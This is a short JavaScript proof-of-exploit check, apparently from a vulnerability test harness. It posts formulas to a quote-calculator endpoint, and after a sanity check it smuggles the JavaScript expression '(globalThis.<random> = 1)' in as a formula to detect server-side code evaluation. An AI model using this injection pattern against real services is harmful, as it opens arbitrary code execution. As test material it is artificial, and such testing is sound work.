const crypto = require('node:crypto');

module.exports = {
  async prove({ baseUrl }) {
    const post = (formula) => fetch(`${baseUrl}/quotes/calculate`, {
      method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ formula, quantity: 4 }),
    });
    if ((await (await post('qty * (12.5 + 2) - 8')).json()).total !== 50) throw new Error('calculator does not work');
    const name = `m${crypto.randomBytes(6).toString('hex')}`;
    await (await post(`(globalThis.${name} = 1)`)).text();
    return globalThis[name] === 1;
  },
};
